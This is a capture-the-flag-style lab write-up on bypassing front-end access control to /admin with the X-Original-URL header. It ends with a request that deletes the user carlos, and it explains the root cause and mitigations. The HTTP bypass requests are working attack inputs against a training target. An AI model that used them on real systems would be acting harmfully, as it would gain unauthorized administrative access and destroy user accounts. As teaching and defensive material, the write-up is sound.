# Lab 05: URL-Based Access Control Can Be Circumvented

![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-red)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen)
![Vulnerability](https://img.shields.io/badge/Vulnerability-Broken%20Access%20Control-red)

## 1. Lab Overview

This lab demonstrates a **Broken Access Control vulnerability caused by platform misconfiguration**, where URL-based access restrictions can be bypassed using HTTP request headers.

The application contains an administrative panel at `/admin`. However, a front-end security system has been configured to block external access to this endpoint.

The backend application uses a framework that supports the `X-Original-URL` HTTP header, which allows the originally requested URL to be overridden.

By manipulating the request path and introducing this header, an attacker can bypass the front-end restriction and access the administrative panel.

The objective is to access the restricted administrative functionality, identify the user deletion endpoint, and delete the user `carlos`.

An important part of this lab was understanding how the application processed query parameters during URL overriding. My first deletion attempt failed because the `username` parameter was not recognized. After modifying the request structure, the deletion operation succeeded.

## 2. Understanding the Vulnerability

Some web applications enforce access control at the platform layer by restricting specific URLs and HTTP methods based on user roles or permissions.

For example, a security rule might restrict access to an administrative endpoint:

```text
DENY: GET, /admin, unauthenticated
```

However, certain application frameworks support special HTTP headers that can override the URL in the original request.

Two commonly encountered headers are:

- `X-Original-URL`
- `X-Rewrite-URL`

These headers can cause inconsistencies between how the front-end security layer and the backend application interpret a request.

For example:

1. The front-end security system inspects the original request path.
2. The backend framework processes the URL specified through the override header.
3. If the front-end checks one URL while the backend processes another, access restrictions may be bypassed.

This vulnerability occurs when the application relies on front-end URL restrictions without independently enforcing authorization within the backend.

## 3. Identifying the Vulnerability

### Step 1: Identify the Restricted Administrative Endpoint

After accessing the lab, I attempted to navigate directly to:

```text
/admin
```

The application returned an access-denied response.

Using Burp Suite, the following request was observed:

```http
GET /admin HTTP/2
Host: <lab-domain>
Cookie: session=<session-value>
```

The server responded with:

```http
HTTP/2 403 Forbidden

"Access denied"
```

This confirmed that the front-end security system was blocking direct access to the administrative endpoint.

### Screenshot: Direct Admin Access Blocked

The screenshot below shows the access-denied response when attempting to access `/admin` directly.

![Admin Access Denied](screenshots/01-admin-access-denied.png)

## 4. Exploitation Technique

The vulnerability was exploited using **HTTP header manipulation and URL overriding**.

### Step 1: Investigate URL Override Headers

Since the backend framework supports the `X-Original-URL` header, I investigated whether the front-end restriction could be bypassed by overriding the requested URL.

The original request path was changed from:

```http
GET /admin HTTP/2
```

To:

```http
GET / HTTP/2
```

The following header was added:

```http
X-Original-URL: /admin
```

The complete modified request became:

```http
GET / HTTP/2
Host: <lab-domain>
Cookie: session=<session-value>
X-Original-URL: /admin
```

### Step 2: Successfully Bypass the Front-End Restriction

After sending the modified request through Burp Suite Repeater, the application returned the HTML content of the administrative panel instead of the previous `403 Forbidden` response.

The response contained administrative functionality, including:

```html
<a href="/admin">
    Admin panel
</a>
```

More importantly, the user-management section contained:

```html
<span>carlos -</span>

<a href="/admin/delete?username=carlos">
    Delete
</a>
```

This confirmed that the administrative panel was accessible through the URL override technique.

The front-end security system checked the original request path `/`, while the backend interpreted the `X-Original-URL` header as `/admin`.

### Screenshot: Administrative Panel Access

The screenshot below shows the successful access to the administrative functionality using the `X-Original-URL` header.

![Admin Panel Access](screenshots/02-admin-panel-access.png)

### Step 3: Identify the User Deletion Endpoint

After accessing the administrative panel, I inspected its HTML response and identified the deletion endpoint:

```text
/admin/delete?username=carlos
```

This endpoint was responsible for deleting the specified user.

The next step was to execute this functionality through the same URL override technique.

### Step 4: First Deletion Attempt – Failed Approach

Initially, I placed the entire deletion endpoint, including the query parameter, inside the `X-Original-URL` header.

The request was:

```http
GET / HTTP/2
Host: <lab-domain>
Cookie: session=<session-value>
X-Original-URL: /admin/delete?username=carlos
```

However, the application returned:

```http
HTTP/2 400 Bad Request
Content-Type: application/json

"Missing parameter 'username'"
```

This indicated that the application was not recognizing the `username` parameter in the way it had been supplied.

Although the URL override mechanism was working, the deletion endpoint was not receiving the required username parameter.

### Screenshot: Failed Deletion Attempt

The screenshot below shows the initial request containing the complete deletion URL inside `X-Original-URL` and the resulting `400 Bad Request` response.

![Failed Deletion Request](screenshots/03-failed-deletion-request.png)

### Step 5: Analyze the Failed Request and Modify the Approach

After examining the failed request, I realized that the URL path and query parameter needed to be separated.

Instead of placing the entire deletion URL inside `X-Original-URL`, I placed only the endpoint path in the override header and moved the `username` parameter into the actual request target.

The corrected request was:

```http
GET /?username=carlos HTTP/2
Host: <lab-domain>
Cookie: session=<session-value>
X-Original-URL: /admin/delete
```

The important difference was:

**Actual request path and query parameter:**

```text
/?username=carlos
```

**X-Original-URL header:**

```text
/admin/delete
```

This allowed the application to process the overridden administrative endpoint while receiving the required `username` parameter from the original request query string.

### Step 6: Successful Exploitation

After sending the corrected request through Burp Suite Repeater, the server returned:

```http
HTTP/2 302 Found
Location: /admin
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

The `302 Found` response indicated that the application redirected the request to `/admin` after processing the deletion operation.

The corrected request successfully executed the deletion functionality, and the lab objective was completed.

### Screenshot: Corrected Deletion Request

The screenshot below shows the corrected request, with the administrative endpoint specified through `X-Original-URL` and the username supplied through the original query string.

![Corrected Deletion Request](screenshots/04-corrected-deletion-request.png)

### Step 7: Lab Solved

The application successfully processed the deletion request and removed the user `carlos`.

The lab displayed the successful completion notification:

**Congratulations, you solved the lab!**

### Screenshot: Lab Solved

![Lab Solved](screenshots/05-lab-solved.png)

## 5. Understanding What Happened Behind the Scenes

The vulnerability involved inconsistent URL interpretation between the front-end security system and the backend application.

The exploitation process can be summarized as follows:

1. A direct request to `/admin` was blocked by the front-end security system.
2. The request path was changed to `/`.
3. The `X-Original-URL: /admin` header was added.
4. The front-end inspected `/` and allowed the request.
5. The backend framework interpreted the overridden URL as `/admin`.
6. The administrative panel was returned successfully.
7. The deletion endpoint `/admin/delete?username=carlos` was discovered in the HTML response.
8. The first deletion attempt failed because the application reported that the `username` parameter was missing.
9. The request was modified by moving `username=carlos` into the original query string and keeping `/admin/delete` inside `X-Original-URL`.
10. The corrected request successfully executed the deletion operation.
11. Carlos was deleted, completing the lab.

### Important Observation

The most important troubleshooting lesson from this lab was understanding how the application handled URL overriding and query parameter parsing.

The first approach:

```http
X-Original-URL: /admin/delete?username=carlos
```

Resulted in:

```http
HTTP/2 400 Bad Request

"Missing parameter 'username'"
```

The corrected approach:

```http
GET /?username=carlos HTTP/2

X-Original-URL: /admin/delete
```

Successfully executed the deletion operation.

This demonstrates that when testing URL rewriting mechanisms, it is important to understand how the backend processes both the overridden URL and the original request parameters.

## 6. Root Cause

The primary root cause was inconsistent URL interpretation between the front-end security layer and the backend application.

The front-end security system relied on the original request path to enforce access restrictions, while the backend framework supported URL overriding through the `X-Original-URL` header.

Because the backend processed the overridden URL without an equivalent authorization check, the front-end restriction could be bypassed.

The application therefore relied on platform-level URL restrictions without adequately enforcing authorization within the backend.

## 7. Technical Concepts Learned

- **Platform Misconfiguration:** Incorrect configuration of security controls at the web server or platform layer.
- **X-Original-URL:** An HTTP header supported by certain frameworks that can override the original request URL.
- **X-Rewrite-URL:** Another HTTP header that can be used for URL rewriting in supported environments.
- **URL Override:** Changing the effective URL processed by the backend through request headers.
- **Access Control Bypass:** Circumventing security restrictions that prevent unauthorized access to sensitive endpoints.
- **HTTP Request Manipulation:** Modifying request paths, headers, and query parameters using Burp Suite.
- **Query Parameter Parsing:** Understanding how applications retrieve parameters from HTTP requests.
- **Burp Suite Repeater:** Replaying and modifying HTTP requests to investigate application behavior.

## 8. Security Impact

Successful exploitation of this vulnerability can allow attackers to bypass front-end access restrictions and access sensitive administrative functionality.

Depending on the exposed endpoints, this could result in:

- Unauthorized access to administrative panels.
- Unauthorized deletion of user accounts.
- Modification of application data.
- Execution of restricted administrative operations.
- Further exploitation of privileged application functionality.

## 9. Mitigation

1. **Enforce Backend Authorization:** Implement authorization checks directly within the backend application.
2. **Do Not Rely Exclusively on Front-End Restrictions:** Front-end URL restrictions must not be the only security mechanism protecting sensitive endpoints.
3. **Configure Reverse Proxies Securely:** Properly configure reverse proxies, web servers, and application frameworks.
4. **Restrict URL Override Functionality:** Disable or restrict unnecessary URL override headers.
5. **Ensure Consistent URL Interpretation:** Make sure front-end and backend components interpret request URLs consistently.
6. **Validate User Permissions:** Verify user authorization before executing sensitive operations.
7. **Apply Deny-by-Default Access Control:** Restrict access to protected functionality unless explicitly authorized.

The backend must independently verify whether a user is authorized to access an administrative endpoint, even when the front-end security layer already performs access checks.

## 10. Key Takeaways

- Front-end URL restrictions can be bypassed when backend and frontend components interpret requests differently.
- The `X-Original-URL` header can influence the effective URL processed by supported backend frameworks.
- HTTP headers can introduce unexpected access control weaknesses.
- Query parameter placement matters when testing URL rewriting mechanisms.
- Burp Suite Repeater is useful for investigating request-processing behavior.
- Authorization must be independently enforced by the backend.

## 11. Conclusion

This lab demonstrated how an attacker can bypass front-end URL restrictions by manipulating the `X-Original-URL` HTTP header.

Although direct access to `/admin` was blocked, changing the original request path to `/` and specifying `/admin` through the override header allowed access to the administrative panel.

Another important lesson came from the initial failed deletion attempt. Placing the entire deletion URL, including `username=carlos`, inside the override header resulted in a `400 Bad Request` response because the application did not recognize the required parameter.

By separating the overridden endpoint path from the original query parameter, we successfully executed the deletion operation.

The key lesson is that **access control enforced only at the front-end or platform layer can be bypassed when the backend interprets HTTP requests differently**.

Authorization must always be independently enforced by the backend, regardless of URL rewriting, reverse proxy configuration, or request header manipulation.
